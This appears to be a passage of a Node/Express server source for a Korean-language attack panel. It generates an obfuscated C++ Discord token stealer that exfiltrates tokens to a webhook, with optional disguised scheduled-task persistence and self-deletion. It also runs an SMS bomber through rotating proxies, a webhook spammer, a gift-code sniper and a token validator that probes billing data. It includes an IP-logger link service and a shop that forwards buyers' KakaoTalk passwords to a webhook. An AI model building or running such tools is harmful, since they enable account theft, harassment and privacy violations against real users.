  'std::wstring GetWebhook() {',
  ' std::string s;',
  ' for (size_t i = 0; i < sizeof(kEnc); ++i) s.push_back((char)(kEnc[i] ^ kKey));',
  ' return Widen(s);',
  '}',
  'std::string ReadBinary(const fs::path& p) {',
  ' std::ifstream f(p, std::ios::binary);',
  ' if (!f) return {};',
  ' std::ostringstream ss; ss << f.rdbuf(); return ss.str();',
  '}',
  'std::vector<std::string> Extract(const std::string& blob) {',
  ' std::vector<std::string> hits;',
  ' static const std::regex re(R"((mfa\.[\w-]{80,90}|[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}))");',
  ' for (auto it = std::sregex_iterator(blob.begin(), blob.end(), re); it != std::sregex_iterator(); ++it) {',
  ' std::string t = it->str(); bool dup = false;',
  ' for (auto& h : hits) if (h == t) { dup = true; break; }',
  ' if (!dup) hits.push_back(t);',
  ' }',
  ' return hits;',
  '}',
  'std::string JsonEscape(const std::string& s) {',
  ' std::string o; o.reserve(s.size() + 8);',
  ' for (char c : s) {',
  ' if (c == \'"\' || c == \'\\\\\') { o.push_back(\'\\\\\'); o.push_back(c); }',
  ' else if (c == \'\\n\') o += "\\\\n";',
  ' else if (c == \'\\r\') o += "\\\\r";',
  ' else o.push_back(c);',
  ' }',
  ' return o;',
  '}',
  'bool PostJson(const std::wstring& url, const std::string& utf8Body) {',
  ' URL_COMPONENTS uc{ sizeof(uc) };',
  ' wchar_t host[256]{}, path[2048]{};',
  ' uc.lpszHostName = host; uc.dwHostNameLength = 256;',
  ' uc.lpszUrlPath = path; uc.dwUrlPathLength = 2048;',
  ' if (!WinHttpCrackUrl(url.c_str(), 0, 0, &uc)) return false;',
  ' HINTERNET s = WinHttpOpen(L"Microsoft Windows/10.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);',
  ' if (!s) return false;',
  ' HINTERNET c = WinHttpConnect(s, host, uc.nPort, 0);',
  ' if (!c) { WinHttpCloseHandle(s); return false; }',
  ' DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;',
  ' HINTERNET r = WinHttpOpenRequest(c, L"POST", path, nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);',
  ' if (!r) { WinHttpCloseHandle(c); WinHttpCloseHandle(s); return false; }',
  ' WinHttpAddRequestHeaders(r, L"Content-Type: application/json\\r\\n", (DWORD)-1, WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);',
  ' BOOL ok = WinHttpSendRequest(r, WINHTTP_NO_ADDITIONAL_HEADERS, 0, (LPVOID)utf8Body.data(), (DWORD)utf8Body.size(), (DWORD)utf8Body.size(), 0);',
  ' if (ok) ok = WinHttpReceiveResponse(r, nullptr);',
  ' WinHttpCloseHandle(r); WinHttpCloseHandle(c); WinHttpCloseHandle(s);',
  ' return ok != FALSE;',
  '}',
  'int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {',
  ' wchar_t self[MAX_PATH]{};',
  ' GetModuleFileNameW(NULL, self, MAX_PATH);',
  '#ifdef PERSIST',
  ' std::wstring cmd = L"schtasks /create /tn \\"MicrosoftEdgeUpdate\\" /tr \\"";',
  ' cmd += self; cmd += L"\\" /sc onlogon /f";',
  ' std::string cmdN = Narrow(cmd); WinExec(cmdN.c_str(), SW_HIDE);',
  '#endif',
  ' std::wstring appdata = GetAppData();',
  ' std::vector<std::wstring> roots = {',
  ' appdata + L"\\\\discord\\\\Local Storage\\\\leveldb",',
  ' appdata + L"\\\\discordcanary\\\\Local Storage\\\\leveldb",',
  ' appdata + L"\\\\discordptb\\\\Local Storage\\\\leveldb",',
  ' appdata + L"\\\\Lightcord\\\\Local Storage\\\\leveldb",',
  ' appdata + L"\\\\DiscordDevelopment\\\\Local Storage\\\\leveldb",',
  ' };',
  ' std::vector<std::string> all;',
  ' std::error_code ec;',
  ' for (auto& r : roots) {',
  ' if (!fs::exists(r, ec)) continue;',
  ' for (auto& e : fs::directory_iterator(r, ec)) {',
  ' std::string name = e.path().filename().string();',
  ' if (name.size() < 4) continue;',
  ' std::string ext = name.substr(name.size() - 4);',
  ' if (ext != ".ldb" && ext != ".log") continue;',
  ' for (auto& h : Extract(ReadBinary(e.path()))) {',
  ' bool dup = false;',
  ' for (auto& a : all) if (a == h) { dup = true; break; }',
  ' if (!dup) all.push_back(h);',
  ' }',
  ' }',
  ' }',
  ' if (!all.empty()) {',
  ' std::string body = "{\\"content\\":\\"**tokens**\\\\n";',
  ' for (auto& t : all) body += "\\x60" + JsonEscape(t) + "\\x60\\\\n";',
  ' body += "\\"}";',
  ' PostJson(GetWebhook(), body);',
  ' }',
  '#ifdef SELFDELETE',
  ' MoveFileExW(self, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);',
  '#endif',
  ' return 0;',
  '}'
].join('\n');

/* ── 워커: SMS ── */
function pickAgent(urlStr, proxyUrl) {
  if (urlStr.startsWith('https://')) return new HttpsProxyAgent(proxyUrl);
  return new HttpProxyAgent(proxyUrl);
}

async function smsWorker(runId, phones, proxies, activeEndpoints, threads, delayMs, maxSeconds) {
  const parsed = phones.map(p => splitPhone(p));
  const start = Date.now();
  const isAlive = () => state.smsRunId === runId && state.jobs.get('sms') && state.jobs.get('sms').running;

  const sendOne = async () => {
    if (!isAlive()) return;
    const ep = activeEndpoints[Math.floor(Math.random() * activeEndpoints.length)];
    const p = parsed[Math.floor(Math.random() * parsed.length)];
    const proxyRaw = proxies[Math.floor(Math.random() * proxies.length)];
    const proxyUrl = proxyRaw.includes('://') ? proxyRaw : 'http://' + proxyRaw;
    const url = (typeof ep.url === 'function') ? ep.url(p) : ep.url;
    const headers = Object.assign(
      { 'User-Agent': 'Mozilla/5.0', 'Accept': 'application/json, text/plain, */*' },
      ep.headers || {}
    );
    const payload = ep.payload(p);

    let finalUrl = url;
    let body;
    let method = ep.method || 'POST';

    if (method === 'GET') {
      if (ep.type === 'json' || ep.type === 'form') {
        const u = new URL(url);
        Object.keys(payload).forEach(k => {
          if (payload[k] !== null && payload[k] !== undefined) u.searchParams.set(k, String(payload[k]));
        });
        finalUrl = u.toString();
      }
    } else if (ep.type === 'json') {
      headers['Content-Type'] = 'application/json';
      body = JSON.stringify(payload);
    } else if (ep.type === 'form') {
      headers['Content-Type'] = 'application/x-www-form-urlencoded';
      body = new URLSearchParams(payload).toString();
    }

    try {
      const agent = pickAgent(finalUrl, proxyUrl);
      const res = await fetch(finalUrl, { method, headers, body, agent, timeout: 4000 });
      const text = await res.text();
      const ok = ep.success(res.status, text);
      if (ok) {
        state.smsSent++;
        jobLog('sms', '[+] ' + ep.name + ' ' + res.status);
      } else {
        state.smsFail++;
        if (res.status === 403 || res.status === 429) jobLog('sms', '[-] ' + ep.name + ' 밴 ' + res.status);
      }
    } catch (e) {
      state.smsFail++;
    } finally {
      if (delayMs > 0) await new Promise(r => setTimeout(r, delayMs));
    }
  };

  const inflight = new Set();
  const track = (p) => { inflight.add(p); p.finally(() => inflight.delete(p)); };

  try {
    while (isAlive()) {
      if (maxSeconds > 0 && (Date.now() - start) >= maxSeconds * 1000) {
        jobLog('sms', '[*] 설정 시간 지남 — 자동 종료');
        state.jobs.get('sms').running = false;
        state.smsRunId = '';
        break;
      }
      while (inflight.size < threads && isAlive()) {
        track(sendOne().catch(() => {}));
      }
      await new Promise(r => setTimeout(r, 10));
    }
    await Promise.allSettled([...inflight]);
  } finally {
    const j = state.jobs.get('sms');
    if (j) j.running = false;
  }
}

/* ── 워커: 웹훅 ── */
async function whWorker(runId, urls, messages, count, delayMs, embed, threads) {
  const isAlive = () => state.whRunId === runId && state.jobs.get('webhook') && state.jobs.get('webhook').running;
  const total = urls.length * count;

  const sendOne = async (url) => {
    if (!isAlive()) return;
    const msg = messages[Math.floor(Math.random() * messages.length)];
    const payload = embed
      ? { embeds: [{ description: msg, color: 0xff1f3d }] }
      : { content: msg };
    const tag = url.slice(-10);
    try {
      const res = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload),
        timeout: 8000
      });
      if (res.status === 200 || res.status === 204) {
        state.whSent++;
        jobLog('webhook', '[+] ' + tag);
      } else if (res.status === 429) {
        let wait = 1;
        try { wait = (await res.json()).retry_after || 1; } catch (e) {}
        jobLog('webhook', '[!] ' + tag + ' 429 ' + wait.toFixed(1) + 's');
        await new Promise(r => setTimeout(r, wait * 1000));
      } else {
        state.whFail++;
        jobLog('webhook', '[-] ' + tag + ' ' + res.status);
      }
    } catch (e) {
      state.whFail++;
      jobLog('webhook', '[-] ' + tag + ' ' + (e && e.name ? e.name : 'ERR'));
    } finally {
      if (delayMs > 0) await new Promise(r => setTimeout(r, delayMs));
    }
  };

  const inflight = new Set();
  const track = (p) => { inflight.add(p); p.finally(() => inflight.delete(p)); };

  try {
    while (isAlive()) {
      while (inflight.size < threads && isAlive()) {
        track(sendOne(urls[Math.floor(Math.random() * urls.length)]).catch(() => {}));
      }
      if ((state.whSent + state.whFail) >= total) break;
      await new Promise(r => setTimeout(r, 50));
    }
    await Promise.allSettled([...inflight]);
  } finally {
    const j = state.jobs.get('webhook');
    if (j) j.running = false;
  }
}

/* ── 워커: 니트로 ── */
async function nitroWorker(runId, tokens, channels, keyword) {
  const isAlive = () => state.nitroRunId === runId && state.jobs.get('nitro') && state.jobs.get('nitro').running;
  const seen = new Set();
  const lastIds = new Map();

  const pollOne = async (token, channel) => {
    const key = token.slice(0, 12) + ':' + channel;
    const tg = token.slice(-4);
    const headers = { Authorization: token, 'User-Agent': 'Mozilla/5.0' };
    while (isAlive()) {
      let url = 'https://discord.com/api/v9/channels/' + channel + '/messages?limit=20';
      if (lastIds.get(key)) url += '&after=' + lastIds.get(key);
      try {
        const res = await fetch(url, { headers, timeout: 10000 });
        if (res.status === 200) {
          const msgs = await res.json();
          for (const m of msgs) {
            if (seen.has(m.id)) continue;
            seen.add(m.id);
            if (seen.size > 5000) seen.clear();
            const cur = lastIds.get(key) || '0';
            try { if (BigInt(m.id) > BigInt(cur)) lastIds.set(key, m.id); } catch (e) {}
            const content = m.content || '';
            let hit = null;
            if (keyword) {
              try {
                const re = new RegExp(keyword);
                const mm = content.match(re);
                if (mm) hit = ['kw', mm[0]];
              } catch (e) {
                if (content.toLowerCase().indexOf(keyword.toLowerCase()) !== -1) hit = ['kw', keyword];
              }
            } else {
              const mm = content.match(/(?:discord\.gift\/|discord\.com\/gifts\/|discordapp\.com\/gifts\/)([A-Za-z0-9_-]{16,24})/);
              if (mm) hit = ['nitro', mm[1]];
            }
            if (!hit) continue;
            jobLog('nitro', '[!] [' + tg + '] ' + hit[0] + ' ' + hit[1]);
            if (hit[0] === 'nitro') {
              try {
                const cr = await fetch('https://discord.com/api/v9/entitlements/gift-codes/' + hit[1] + '/redeem', {
                  method: 'POST', headers, body: '{}', timeout: 8000
                });
                if (cr.status === 200) jobLog('nitro', '[+] CLAIMED ' + hit[1]);
                else jobLog('nitro', '[-] ' + hit[1] + ' ' + cr.status);
              } catch (e) {}
            }
          }
        } else if (res.status === 401 || res.status === 403) {
          jobLog('nitro', '[-] [' + tg + '] 토큰무효 ' + res.status);
          return;
        } else if (res.status === 429) {
          let w = 2;
          try { w = (await res.json()).retry_after || 2; } catch (e) {}
          await new Promise(r => setTimeout(r, w * 1000));
          continue;
        }
      } catch (e) {}
      await new Promise(r => setTimeout(r, 2000));
    }
  };

  try {
    const pending = [];
    for (const t of tokens) for (const ch of channels) pending.push(pollOne(t, ch));
    await Promise.allSettled(pending);
  } finally {
    const j = state.jobs.get('nitro');
    if (j) j.running = false;
  }
}

/* ── 워커: 토큰검사 ── */
async function tokWorker(runId, tokens, billing) {
  const isAlive = () => state.tokRunId === runId && state.jobs.get('token') && state.jobs.get('token').running;

  const check = async (t) => {
    if (!isAlive()) return;
    const headers = { Authorization: t, 'User-Agent': 'Mozilla/5.0' };
    const short = t.slice(0, 20);
    try {
      const res = await fetch('https://discord.com/api/v9/users/@me', { headers, timeout: 10000 });
      if (res.status === 200) {
        const u = await res.json();
        let line = '[+] ' + (u.username || '?') + '#' + (u.discriminator || '0') + ' | id:' + (u.id || '?') + ' | ' + (u.email || '?');
        if (billing) {
          try {
            const br = await fetch('https://discord.com/api/v9/users/@me/billing/payment-sources', { headers, timeout: 8000 });
            if (br.status === 200) {
              const ps = await br.json();
              line += ' | cards:' + ps.length;
            }
          } catch (e) {}
        }
        state.tokValid++;
        jobLog('token', line);
      } else {
        state.tokInvalid++;
        jobLog('token', '[-] ' + short + '... (' + res.status + ')');
      }
    } catch (e) {
      state.tokInvalid++;
      jobLog('token', '[-] ' + short + '... ' + (e && e.name ? e.name : 'ERR'));
    }
  };

  try {
    await Promise.all(tokens.map(t => check(t)));
  } finally {
    const j = state.jobs.get('token');
    if (j) j.running = false;
  }
}

/* ── 회원가입 / 로그인 / 계정 ── */
app.post('/api/signup', (req, res) => {
  const ip = clientIp(req);
  if (!rateLimit('signup:' + ip, 5, 10 * 60 * 1000)) return res.status(429).json({ error: 'too many attempts' });
  const b = req.body || {};
  const username = String(b.username || '').trim();
  const password = String(b.password || '');
  if (!/^[A-Za-z0-9_]{3,24}$/.test(username)) return res.status(400).json({ error: '아이디는 영문/숫자 3~24자' });
  if (password.length < 6) return res.status(400).json({ error: '비밀번호는 6자 이상' });
  if (state.accounts.has(username)) return res.status(409).json({ error: '이미 있는 아이디' });
  if (state.accounts.size >= MAX_ACCOUNTS) return res.status(400).json({ error: '계정 한도 도달' });

  state.accounts.set(username, { username, password, role: 'user', createdAt: Date.now() });
  const token = crypto.randomBytes(24).toString('hex');
  state.sessions.set(token, { user: username, role: 'user', exp: Date.now() + 3 * 60 * 60 * 1000 });
  capSessionsFor(username);
  capSessionsTotal();
  res.json({ token, username, role: 'user', expiresInMs: 3 * 60 * 60 * 1000 });
});

app.post('/api/login', (req, res) => {
  const ip = clientIp(req);
  if (!rateLimit('login:' + ip, 8, 60 * 1000)) return res.status(429).json({ error: 'too many attempts' });
  const { username, password } = req.body || {};
  const acct = state.accounts.get(String(username || SEED_USER));
  if (!acct || !password || !safeEqual(password, acct.password)) {
    return res.status(401).json({ error: 'wrong credentials' });
  }
  const token = crypto.randomBytes(24).toString('hex');
  state.sessions.set(token, { user: acct.username, role: acct.role, exp: Date.now() + 3 * 60 * 60 * 1000 });
  capSessionsFor(acct.username);
  capSessionsTotal();
  res.json({ token, username: acct.username, role: acct.role, expiresInMs: 3 * 60 * 60 * 1000 });
});

app.post('/api/logout', auth, (req, res) => {
  state.sessions.delete(req.headers['x-admin-token']);
  res.json({ ok: true });
});

app.get('/api/admin/info', adminAuth, (req, res) => {
  res.json({
    accounts: [...state.accounts.values()].map(a => ({ username: a.username, role: a.role, createdAt: a.createdAt })),
    smsPassword: state.smsPassword,
    tokenPassword: state.tokenPassword,
    nextRotationMs: Math.max(0, state.nextRotation - Date.now())
  });
});

app.post('/api/admin/accounts', adminAuth, (req, res) => {
  const { username, password, role } = req.body || {};
  if (!username || !password) return res.status(400).json({ error: 'username + password required' });
  if (String(password).length < 4) return res.status(400).json({ error: 'password too short' });
  if (state.accounts.has(username)) return res.status(409).json({ error: 'username exists' });
  state.accounts.set(username, {
    username: String(username),
    password: String(password),
    role: role === 'owner' ? 'owner' : 'admin',
    createdAt: Date.now()
  });
  res.json({ ok: true, username });
});

app.post('/api/admin/password', adminAuth, (req, res) => {
  const { username, password } = req.body || {};
  const acct = state.accounts.get(username);
  if (!acct) return res.status(404).json({ error: 'no such account' });
  if (!password || String(password).length < 4) return res.status(400).json({ error: 'password too short' });
  acct.password = String(password);
  res.json({ ok: true });
});

app.delete('/api/admin/accounts/:username', adminAuth, (req, res) => {
  const u = req.params.username;
  if (u === SEED_USER) return res.status(400).json({ error: 'cannot delete seed owner' });
  if (!state.accounts.has(u)) return res.status(404).json({ error: 'not found' });
  state.accounts.delete(u);
  purgeSessionsFor(u);
  res.json({ ok: true });
});

/* ── 상점 / 주문 ── */
app.get('/api/products', (req, res) => {
  res.json(state.products.map(p => ({
    id: p.id, name: p.name, price: p.price, desc: p.desc,
    requiresAccount: !!p.requiresAccount
  })));
});

app.post('/api/order', async (req, res) => {
  if (!rateLimit('order:' + clientIp(req), 30, 60000)) return res.status(429).json({ error: 'too many requests' });
  const body = req.body || {};
  const prod = findProduct(body.productId);
  if (!prod) return res.status(404).json({ error: 'product not found' });

  let by = '';
  const tk = req.headers['x-admin-token'];
  const ss = tk && state.sessions.get(tk);
  if (ss && Date.now() < ss.exp) by = ss.user;

  let kakaoId = '';
  let kakaoPw = '';
  let note = '';
  if (prod.requiresAccount) {
    kakaoId = String(body.kakaoId || '').trim().slice(0, 120);
    kakaoPw = String(body.kakaoPw || '').trim().slice(0, 120);
    note = String(body.note || '').trim().slice(0, 500);
    if (!kakaoId || !kakaoPw) return res.status(400).json({ error: 'kakaoId + kakaoPw required' });
  }

  const orderId = 'OW' + crypto.randomBytes(4).toString('hex').toUpperCase();
  const code = 'CODE-' + crypto.randomBytes(3).toString('hex').toUpperCase();
  const unlockKey = crypto.randomBytes(16).toString('hex');

  const order = {
    orderId, code, unlockKey,
    by,
    productId: prod.id, productName: prod.name, price: prod.price,
    productFileName: prod.fileName,
    productFileId: prod.fileId || null,
    productContent: prod.content || '',
    kakaoId, kakaoPw, note,
    status: 'pending', paid: false, createdAt: Date.now()
  };
  capOrder(order);

  if (SALE_WEBHOOK) {
    let msg = '**신규 주문**\n' +
      '주문번호: ' + orderId + '\n' +
      '상품: ' + prod.name + ' (' + prod.price + '원)\n' +
      '구매코드: ' + code + '\n';
    if (by) msg += '주문자: ' + by + '\n';
    if (kakaoId) msg += '카톡 아이디: ' + kakaoId + '\n카톡 비번: ' + kakaoPw + '\n';
    if (note) msg += '메모: ' + note + '\n';
    msg += '입금확인 후 잠금키: ' + unlockKey;

    fetch(SALE_WEBHOOK, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ content: msg }),
      timeout: 5000
    }).catch(() => {});
  }

  res.json({ orderId, code, productName: prod.name, price: prod.price, status: 'pending' });
});

app.post('/api/order/verify', (req, res) => {
  const order = state.ordersByCode.get(req.body && req.body.code);
  if (!order) return res.status(404).json({ error: 'invalid code' });
  if (!order.paid) return res.json({ status: 'pending', message: '입금 확인 대기중입니다.' });
  const prod = findProduct(order.productId);
  res.json({
    status: 'paid',
    fileName: (prod && prod.fileName) || order.productFileName || 'file.bin',
    downloadUrl: '/api/download/' + order.orderId
  });
});

app.get('/api/download/:orderId', (req, res) => {
  const order = state.ordersById.get(req.params.orderId);
  const key = req.headers['x-unlock-key'];
  if (!order || !order.paid || !key || !safeEqual(order.unlockKey, key)) return res.status(403).send('forbidden');

  const prod = findProduct(order.productId);
  const fileId = (prod && prod.fileId) || order.productFileId;
  if (fileId && state.files.has(fileId)) {
    const f = state.files.get(fileId);
    res.setHeader('Content-Disposition', 'attachment; filename="' + f.name + '"');
    return res.type(f.mime || 'application/octet-stream').send(f.buffer);
  }
  const fileName = (prod && prod.fileName) || order.productFileName || 'file.bin';
  const content = prod ? (prod.content || '') : (order.productContent || '');
  res.setHeader('Content-Disposition', 'attachment; filename="' + fileName + '"');
  res.type('text/plain').send(content);
});

/* ── 관리자: 주문 / 업로드 / 상품 편집 ── */
app.get('/api/admin/orders', adminAuth, (req, res) => {
  const list = [...state.ordersById.values()]
    .sort((a, b) => b.createdAt - a.createdAt)
    .map(o => ({
      orderId: o.orderId, code: o.code, unlockKey: o.unlockKey,
      by: o.by || '',
      productId: o.productId, productName: o.productName, price: o.price,
      kakaoId: o.kakaoId || '', kakaoPw: o.kakaoPw || '', note: o.note || '',
      status: o.status, paid: o.paid, createdAt: o.createdAt
    }));
  res.json(list);
});

app.post('/api/admin/confirm', adminAuth, (req, res) => {
  const order = state.ordersById.get(req.body && req.body.orderId);
  if (!order) return res.status(404).json({ error: 'not found' });
  order.paid = true;
  order.status = 'paid';
  res.json({ ok: true, orderId: order.orderId });
});

app.post('/api/admin/upload', adminAuth, (req, res) => {
  const body = req.body || {};
  if (!body.name || !body.dataBase64) return res.status(400).json({ error: 'name + dataBase64 required' });
  const buffer = Buffer.from(body.dataBase64, 'base64');
  if (buffer.length > MAX_FILE_BYTES) return res.status(413).json({ error: 'file too large' });
  while (state.fileStoreBytes + buffer.length > MAX_FILE_STORE && state.files.size) {
    const oldest = state.files.keys().next().value;
    const f = state.files.get(oldest);
    state.fileStoreBytes -= f.buffer.length;
    state.files.delete(oldest);
  }
  const fileId = 'F' + crypto.randomBytes(6).toString('hex');
  state.files.set(fileId, { name: String(body.name), mime: body.mime || 'application/octet-stream', buffer });
  state.fileStoreBytes += buffer.length;
  res.json({ fileId, size: buffer.length });
});

app.get('/api/admin/products', adminAuth, (req, res) => {
  res.json(state.products.map(p => ({
    id: p.id, name: p.name, price: p.price, desc: p.desc,
    requiresAccount: !!p.requiresAccount, fileName: p.fileName
  })));
});

app.post('/api/admin/products', adminAuth, (req, res) => {
  const b = req.body || {};
  if (!b.id || !b.name || !b.price) return res.status(400).json({ error: 'id + name + price required' });
  if (!(Number(b.price) > 0)) return res.status(400).json({ error: 'price must be > 0' });
  if (findProduct(b.id)) return res.status(409).json({ error: 'id exists' });
  state.products.push({
    id: String(b.id),
    name: String(b.name),
    price: Number(b.price),
    desc: String(b.desc || ''),
    requiresAccount: !!b.requiresAccount,
    fileName: String(b.fileName || b.id + '.txt'),
    content: b.content ? String(b.content) : '',
    fileId: b.fileId || null
  });
  res.json({ ok: true, id: b.id });
});

app.put('/api/admin/products/:id', adminAuth, (req, res) => {
  const prod = findProduct(req.params.id);
  if (!prod) return res.status(404).json({ error: 'product not found' });
  const b = req.body || {};
  if (b.name !== undefined) {
    const nm = String(b.name).trim().slice(0, 120);
    if (!nm) return res.status(400).json({ error: 'name required' });
    prod.name = nm;
  }
  if (b.price !== undefined) {
    const pr = Number(b.price);
    if (!(pr > 0)) return res.status(400).json({ error: 'price must be > 0' });
    prod.price = pr;
  }
  if (b.desc !== undefined) prod.desc = String(b.desc).slice(0, 500);
  if (b.requiresAccount !== undefined) prod.requiresAccount = !!b.requiresAccount;
  if (b.fileName !== undefined) {
    const fn = String(b.fileName).slice(0, 120);
    if (fn) prod.fileName = fn;
  }
  if (b.content !== undefined) prod.content = String(b.content);
  res.json({ ok: true, id: prod.id });
});

app.post('/api/admin/products/:id/attach', adminAuth, (req, res) => {
  const prod = findProduct(req.params.id);
  if (!prod) return res.status(404).json({ error: 'product not found' });
  const { fileId } = req.body || {};
  if (!state.files.has(fileId)) return res.status(404).json({ error: 'file not found' });
  prod.fileId = fileId;
  prod.fileName = state.files.get(fileId).name;
  res.json({ ok: true, id: prod.id, fileId, fileName: prod.fileName });
});

app.delete('/api/admin/products/:id', adminAuth, (req, res) => {
  const i = state.products.findIndex(p => p.id === req.params.id);
  if (i === -1) return res.status(404).json({ error: 'not found' });
  state.products.splice(i, 1);
  res.json({ ok: true });
});

/* ── Grabber ── */
app.post('/api/grabber', adminAuth, (req, res) => {
  if (!rateLimit('grab:' + clientIp(req), 20, 60000)) return res.status(429).json({ error: 'rate limited' });
  const { webhook, persist, selfdelete } = req.body || {};
  if (!webhook || !WEBHOOK_RE.test(webhook)) return res.status(400).json({ error: 'invalid webhook url' });
  try {
    const key = crypto.randomInt(1, 256);
    const bytes = Array.from(Buffer.from(webhook, 'utf8'))
      .map(b => '0x' + (b ^ key).toString(16).padStart(2, '0'))
      .join(', ');
    let src = GRABBER_TEMPLATE.replace('__WEBHOOK_BYTES__', bytes).replace('__KEY__', String(key));
    const defines = [];
    if (persist) defines.push('#define PERSIST');
    if (selfdelete) defines.push('#define SELFDELETE');
    if (defines.length) src = defines.join('\n') + '\n' + src;
    res.setHeader('Content-Type', 'application/x-c++src; charset=utf-8');
    res.setHeader('Content-Disposition', 'attachment; filename="grabber.cpp"');
    res.send(src);
  } catch (e) {
    console.error('grabber build error:', e);
    res.status(500).json({ error: 'build failed' });
  }
});

/* ── IP Logger ── */
app.post('/api/links', adminAuth, (req, res) => {
  if (state.links.size >= 200) return res.status(400).json({ error: 'link limit reached' });
  const { url, webhook } = req.body || {};
  if (!url || !validHttpUrl(url)) return res.status(400).json({ error: 'invalid url' });
  if (webhook && !WEBHOOK_RE.test(webhook)) return res.status(400).json({ error: 'invalid webhook' });
  const id = crypto.randomBytes(4).toString('hex');
  state.links.set(id, { id, url, webhook: webhook || '', visits: 0, logs: [] });
  res.json({ id, shortUrl: req.protocol + '://' + req.get('host') + '/l/' + id });
});

app.get('/api/links', adminAuth, (req, res) => res.json([...state.links.values()]));

app.delete('/api/links/:id', adminAuth, (req, res) => {
  state.links.delete(req.params.id);
  res.json({ ok: true });
});

app.get('/l/:id', (req, res) => {
  const link = state.links.get(req.params.id);
  if (!link) return res.status(404).send('not found');
  link.visits++;
  const entry = { ip: clientIp(req), ua: (req.headers['user-agent'] || '').slice(0, 300), time: Date.now() };
  link.logs.push(entry);
  if (link.logs.length > 500) link.logs.shift();
  state.ipLogs.push({ linkId: link.id, ...entry });
  if (state.ipLogs.length > 1000) state.ipLogs.shift();
  if (link.webhook) {
    fetch(link.webhook, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ content: '**방문** ' + link.id + '\nIP: ' + entry.ip + '\nUA: ' + entry.ua }),
      timeout: 5000
    }).catch(() => {});
  }
  res.redirect(link.url);
});

app.get('/api/iplogs', adminAuth, (req, res) => res.json(state.ipLogs.slice(-200)));
app.delete('/api/iplogs', adminAuth, (req, res) => { state.ipLogs.length = 0; res.json({ ok: true }); });

/* ── Job: 실제 워커 ── */
app.post('/api/job/sms/start', adminAuth, (req, res) => {
  if (isJobRunning('sms')) return res.status(400).json({ error: '이미 실행중' });
  const b = req.body || {};
  const phones = String(b.phones || '').split(/\r?\n/).map(s => s.trim()).filter(Boolean);
  if (!phones.length) return res.status(400).json({ error: '전화번호 없음' });
  const proxies = String(b.proxies || '').split(/\r?\n/).map(s => s.trim()).filter(Boolean);
  if (!proxies.length) return res.status(400).json({ error: '프록시 없음' });
  const skip = new Set(String(b.skip || '').split(/[,，\s]+/).map(s => s.trim().toLowerCase()).filter(Boolean));
  const active = SMS_ENDPOINTS.filter(e => !skip.has(e.name.toLowerCase()));
  if (!active.length) return res.status(400).json({ error: '제외 후 엔드포인트 0개' });
  for (const ph of phones) {
    try { splitPhone(ph); } catch (e) { return res.status(400).json({ error: e.message }); }
  }
  const threads = Math.max(1, Math.min(Number(b.threads) || 150, 500));
  const delayMs = Math.max(0, Math.min(Number(b.delay) || 50, 10000));
  const hours = Math.max(0, Math.min(Number(b.hours) || 24, 720));
  const maxSeconds = Math.floor(hours * 3600);

  const runId = crypto.randomBytes(8).toString('hex');
  state.smsRunId = runId;
  state.smsSent = 0; state.smsFail = 0;
  state.logs.sms.length = 0; state.logSeq.sms = 0;
  state.jobs.set('sms', { running: true, stop: false, started: Date.now() });
  jobLog('sms', '[*] 시작 — 활성 ' + active.length + '개 / 제외 ' + skip.size + '개 / ' + (maxSeconds === 0 ? '무제한' : hours + '시간'));
  ensureKeepalive();
  smsWorker(runId, phones, proxies, active, threads, delayMs, maxSeconds).catch(e => {
    jobLog('sms', '[-] 워커 오류: ' + e.message);
    const j = state.jobs.get('sms'); if (j) j.running = false;
  });
  res.json({ ok: true, status: 'started' });
});

app.post('/api/job/webhook/start', adminAuth, (req, res) => {
  if (isJobRunning('webhook')) return res.status(400).json({ error: '이미 실행중' });
  const b = req.body || {};
  const urls = String(b.urls || '').split(/\r?\n/).map(s => s.trim()).filter(Boolean)
    .filter(u => WEBHOOK_RE.test(u));
  if (!urls.length) return res.status(400).json({ error: '유효한 URL 없음' });
  const messages = String(b.msgs || '').split(/\r?\n/).map(s => s.trim()).filter(Boolean);
  if (!messages.length) messages.push('6767');
  const count = Math.max(1, Math.min(Number(b.count) || 10, 1000));
  const threads = Math.max(1, Math.min(Number(b.threads) || 10, 100));
  const embed = !!b.embed;

  const runId = crypto.randomBytes(8).toString('hex');
  state.whRunId = runId;
  state.whSent = 0; state.whFail = 0;
  state.logs.webhook.length = 0; state.logSeq.webhook = 0;
  state.jobs.set('webhook', { running: true, stop: false, started: Date.now() });
  jobLog('webhook', '[*] 시작 — URL ' + urls.length + ' × ' + count);
  ensureKeepalive();
  whWorker(runId, urls, messages, count, 200, embed, threads).catch(e => {
    jobLog('webhook', '[-] 워커 오류: ' + e.message);
    const j = state.jobs.get('webhook'); if (j) j.running = false;
  });
  res.json({ ok: true, status: 'started' });
});

app.post('/api/job/nitro/start', adminAuth, (req, res) => {
  if (isJobRunning('nitro')) return res.status(400).json({ error: '이미 실행중' });
  const b = req.body || {};
  const tokens = String(b.tokens || '').split(/\r?\n/).map(s => {
    let t = s.trim();
    if (t.toLowerCase().startsWith('bearer ')) t = t.slice(7).trim();
    return t;
  }).filter(t => t && t.length >= 20);
  if (!tokens.length) return res.status(400).json({ error: '유효한 토큰 없음' });
  const channels = String(b.channels || '').split(/\r?\n/).map(s => s.trim()).filter(c => /^\d+$/.test(c));
  if (!channels.length) return res.status(400).json({ error: '유효한 채널ID 없음' });
  const keyword = String(b.keyword || '').trim();

  const runId = crypto.randomBytes(8).toString('hex');
  state.nitroRunId = runId;
  state.logs.nitro.length = 0; state.logSeq.nitro = 0;
  state.jobs.set('nitro', { running: true, stop: false, started: Date.now() });
  jobLog('nitro', '[*] 가동 — ' + tokens.length + ' tok × ' + channels.length + ' ch');
  ensureKeepalive();
  nitroWorker(runId, tokens, channels, keyword).catch(e => {
